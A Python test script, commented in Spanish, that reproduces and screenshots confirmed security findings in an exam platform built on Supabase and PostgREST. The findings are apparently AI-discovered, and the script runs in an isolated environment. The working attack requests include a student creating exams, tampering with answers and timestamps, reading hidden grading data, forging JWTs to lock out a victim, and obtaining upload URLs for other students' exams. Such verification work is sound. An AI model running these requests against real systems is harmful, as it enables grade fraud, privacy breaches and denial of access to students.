"""Reproduce, con capturas, los hallazgos confirmados de los agentes de IA (en el VPS, entorno aislado).

    cd pruebas && uv run --project ../loadtests --with playwright --with ansi2html --with pygments \
        python evidencias/ev_agentes_repro.py <salida>
"""

from __future__ import annotations

import base64
import json
import sys
from datetime import UTC, datetime
from pathlib import Path

import httpx

sys.path.insert(0, str(Path(__file__).resolve().parent))
from comun_ev import API, WEB, contexto, iniciar_sesion  # noqa: E402

from captura import cerrar, foto, peticiones  # noqa: E402
from comun import crear_examen, estado_supabase, ingresar, persona  # noqa: E402
from preparar import AUTH_LOCAL  # noqa: E402

OUT = Path(sys.argv[1])
OUT.mkdir(parents=True, exist_ok=True)
S = estado_supabase()
ANON = S["ANON_KEY"]
REST = f"{AUTH_LOCAL}/rest/v1"
res: dict[str, str] = {}


def h(p, extra=None):  # type: ignore[no-untyped-def]
    return {"apikey": ANON, "Authorization": f"Bearer {p.token}", "Prefer": "return=representation", **(extra or {})}


q_mc = {"question_type": "multiple_choice", "statement": "¿Qué capa no importa frameworks?", "points": "2", "options": [{"option_text": "Dominio", "is_correct": True}, {"option_text": "Adaptadores", "is_correct": False}]}
docente = persona("teacher", "Docente Reproducción")

# AS-H01: estudiante crea su propio examen y actúa como docente
atacante, victima = persona(nombre="Atacante"), persona(nombre="Víctima")
img, rs = peticiones(
    [{"metodo": "POST", "url": f"{REST}/exam_sessions", "headers": h(atacante), "json": {"teacher_id": atacante.id, "title": "falso", "starts_at": datetime.now(UTC).isoformat(), "duration_minutes": 60, "access_code": "F" + __import__("secrets").token_hex(3).upper()}, "nota": "un ESTUDIANTE crea un examen directo en la base (PostgREST)"}],
    OUT / "as-h01-a.png", "AS-H01 · paso 1",
)
sid = rs[0].json()[0]["id"] if rs[0].status_code < 300 else None
if sid:
    peticiones(
        [
            {"metodo": "POST", "url": f"{REST}/session_participants", "headers": h(atacante), "json": {"session_id": sid, "student_id": victima.id}, "nota": "matricula a la víctima en su examen falso"},
            {"metodo": "GET", "url": f"{REST}/profiles?id=eq.{victima.id}&select=email,full_name,role", "headers": h(atacante), "nota": "lee el perfil de la víctima"},
            {"metodo": "POST", "url": f"{REST}/decisions", "headers": h(atacante), "json": {"session_id": sid, "student_id": victima.id, "teacher_id": atacante.id, "decision": "confirmed", "justification": "Decisión falsa del atacante"}, "nota": "le registra una decisión «confirmed» falsa"},
            {"metodo": "GET", "url": f"{API}/me/exams/{sid}/decision", "token": victima.token, "token_de": "de la víctima", "nota": "la víctima ve la decisión falsa por la API"},
        ],
        OUT / "as-h01-b.png", "AS-H01 · pasos 2 a 5",
    )
res["AS-H01"] = f"crear examen como estudiante: HTTP {rs[0].status_code}"

# AT-09 / AS-H02: matrícula sin código
e = crear_examen(docente, preguntas=[q_mc])
a = persona()
_, r = peticiones([{"metodo": "POST", "url": f"{API}/exam/{e.id}/enroll", "token": a.token, "token_de": "de estudiante que nunca escribió el código", "json": {"accepts_supervision": True}, "nota": "matrícula con solo el id del examen, sin /sessions/join"}], OUT / "at-09.png", "AT-09 / AS-H02 · matrícula sin código")
res["AT-09"] = f"HTTP {r[0].status_code}"

# AT-11: responde y entrega sin ser admitido
part = httpx.get(f"{REST}/session_participants?session_id=eq.{e.id}&student_id=eq.{a.id}&select=id,verification_status", headers=h(a)).json()[0]
qid = e.preguntas[0]["id"]
correcta = next(o["id"] for o in e.preguntas[0]["options"] if o["option_text"] == "Dominio")
_, r = peticiones(
    [
        {"metodo": "GET", "url": f"{API}/exam/{e.id}/me", "token": a.token, "token_de": "de estudiante", "nota": f"estado: verification_status = {part['verification_status']} (no admitido)"},
        {"metodo": "POST", "url": f"{REST}/answers", "headers": h(a), "json": {"participant_id": part["id"], "question_id": qid, "selected_option_id": correcta}, "nota": "inserta su respuesta directo en la base"},
        {"metodo": "POST", "url": f"{API}/exam/{e.id}/submit", "token": a.token, "token_de": "de estudiante", "nota": "entrega por la API"},
    ],
    OUT / "at-11.png", "AT-11 · responder y entregar sin ser admitido",
)
nota = next(p["score"] for p in httpx.get(f"{API}/sessions/{e.id}/participants", headers=docente.h).json() if p["student_id"] == a.id)
res["AT-11"] = f"insert {r[1].status_code}, submit {r[2].status_code}, nota {nota}"

# AT-13 y AT-14: cambiar respuesta con navegación bloqueada y retrotraer la hora
e2 = crear_examen(docente, preguntas=[q_mc], allow_back_navigation=False)
b = persona()
ingresar(e2, b)
q2 = httpx.get(f"{API}/exam/{e2.id}/questions", headers=b.h).json()[0]
mala = next(o["id"] for o in q2["options"] if o["option_text"] == "Adaptadores")
buena = next(o["id"] for o in q2["options"] if o["option_text"] == "Dominio")
httpx.put(f"{API}/exam/{e2.id}/answers", headers=b.h, json={"answers": [{"question_id": q2["id"], "selected_option_id": mala}]})
_, r = peticiones(
    [
        {"metodo": "PUT", "url": f"{API}/exam/{e2.id}/answers", "token": b.token, "token_de": "de estudiante", "json": {"answers": [{"question_id": q2["id"], "selected_option_id": buena}]}, "nota": "examen sin volver atrás: la API rechaza cambiar la respuesta"},
        {"metodo": "PATCH", "url": f"{REST}/answers?question_id=eq.{q2['id']}", "headers": h(b), "json": {"selected_option_id": buena}, "nota": "la cambia directo en la base"},
        {"metodo": "PATCH", "url": f"{REST}/answers?question_id=eq.{q2['id']}", "headers": h(b), "json": {"answered_at": "2026-01-01T00:00:00Z"}, "nota": "y retrotrae la hora de respuesta (AT-14)"},
    ],
    OUT / "at-13.png", "AT-13 / AT-14 · cambiar la respuesta y su hora por la base",
)
res["AT-13"] = f"API {r[0].status_code}, base {r[1].status_code}"
res["AT-14"] = f"base {r[2].status_code}"

# AT-05: leer la corrección tras entregar sin revisión habilitada
httpx.post(f"{API}/exam/{e2.id}/submit", headers=b.h)
_, r = peticiones(
    [
        {"metodo": "GET", "url": f"{API}/exam/{e2.id}/submitted-review", "token": b.token, "token_de": "de estudiante", "nota": "la API niega la revisión (no habilitada)"},
        {"metodo": "GET", "url": f"{REST}/answers?select=question_id,is_correct,points_awarded&question_id=eq.{q2['id']}", "headers": h(b), "nota": "la base sí entrega qué respuesta era correcta"},
    ],
    OUT / "at-05.png", "AT-05 · la corrección visible por la base",
)
res["AT-05"] = f"API {r[0].status_code}, base {r[1].status_code}"

# AS-H07: bloquear a otro estudiante con tokens falsos


def falso(sub: str) -> str:
    enc = lambda d: base64.urlsafe_b64encode(json.dumps(d).encode()).rstrip(b"=").decode()  # noqa: E731
    return enc({"alg": "HS256", "typ": "JWT"}) + "." + enc({"sub": sub, "exp": 9999999999}) + ".firma-falsa"


v7 = persona(nombre="Víctima del límite")
codigos = [httpx.post(f"{API}/sessions/join", headers={"Authorization": f"Bearer {falso(v7.id)}"}, json={"access_code": "ZZZZ"}).status_code for _ in range(10)]
_, r = peticiones(
    [
        {"metodo": "POST", "url": f"{API}/sessions/join", "token": falso(v7.id), "token_de": "FALSO, con el sub de la víctima", "json": {"access_code": "ZZZZ"}, "nota": f"11.º token falso (los 10 anteriores: {codigos})"},
        {"metodo": "POST", "url": f"{API}/sessions/join", "token": v7.token, "token_de": "REAL de la víctima", "json": {"access_code": e.codigo}, "nota": "la víctima intenta entrar a su examen"},
    ],
    OUT / "as-h07.png", "AS-H07 · tokens falsos agotan el límite de la víctima",
)
res["AS-H07"] = f"falsos {codigos}; víctima {r[1].status_code}"

# AT-34 / AS-H06: recursión en RLS de cursos
_, r = peticiones(
    [{"metodo": "GET", "url": f"{REST}/courses?select=*&limit=1", "headers": h(b), "nota": "cursos por PostgREST"}, {"metodo": "GET", "url": f"{REST}/course_enrollments?select=*&limit=1", "headers": h(b), "nota": "matrículas de cursos por PostgREST"}],
    OUT / "at-34.png", "AT-34 / AS-H06 · recursión infinita en las políticas de cursos",
)
res["AT-34"] = f"{r[0].status_code}, {r[1].status_code}"

# AS-H03 y AS-H05
ajeno = crear_examen(persona("teacher"))
_, r = peticiones(
    [
        {"metodo": "POST", "url": f"{API}/evidence/upload-url", "token": a.token, "token_de": "de estudiante NO matriculado", "json": {"session_id": ajeno.id, "student_id": a.id, "kind": "image", "extension": "jpg", "event_type": "extra_person"}, "nota": "URL de subida para un examen ajeno (AS-H03)"},
    ],
    OUT / "as-h03.png", "AS-H03 · subida firmada para un examen ajeno",
)
res["AS-H03"] = f"HTTP {r[0].status_code}"

# AD-03: decimal con coma en la respuesta numérica (navegador real)
e3 = crear_examen(docente, preguntas=[{"question_type": "numeric", "statement": "¿Cuánto vale π con dos decimales?", "points": "2", "correct_numeric_answer": "3.14", "numeric_tolerance": "0.005"}])
c3 = persona(nombre="Estudiante Decimal")
ingresar(e3, c3)
ctx = contexto(estudiante=True)
pg = ctx.new_page()
iniciar_sesion(pg, c3.email)
pg.goto(f"{WEB}/examen/{e3.id}/rendir")
pg.get_by_text("Pregunta 1 de").first.wait_for(timeout=60_000)
campo = pg.locator('input[type="number"]').first
campo.click()
pg.keyboard.type("3,14")
pg.wait_for_timeout(300)
valor_visible = campo.input_value()
pg.locator("h1, h2, body").first.click(position={"x": 5, "y": 5})
pg.wait_for_timeout(2500)
foto(pg, OUT / "ad-03.png")
ctx.close()
guardada = httpx.get(f"{API}/exam/{e3.id}/answers", headers=c3.h).json()
_, r = peticiones([{"metodo": "GET", "url": f"{API}/exam/{e3.id}/answers", "token": c3.token, "token_de": "de estudiante", "nota": f"el estudiante escribió «3,14»; el campo quedó en «{valor_visible}»; esto es lo que guardó el servidor"}], OUT / "ad-03-api.png", "AD-03 · la coma decimal se pierde")
res["AD-03"] = f"escrito 3,14 → campo {valor_visible!r} → guardado {[x.get('numeric_answer') for x in guardada]}"
cerrar()
(OUT / "repro.json").write_text(json.dumps(res, ensure_ascii=False, indent=1), encoding="utf-8")
print(json.dumps(res, ensure_ascii=False, indent=1))
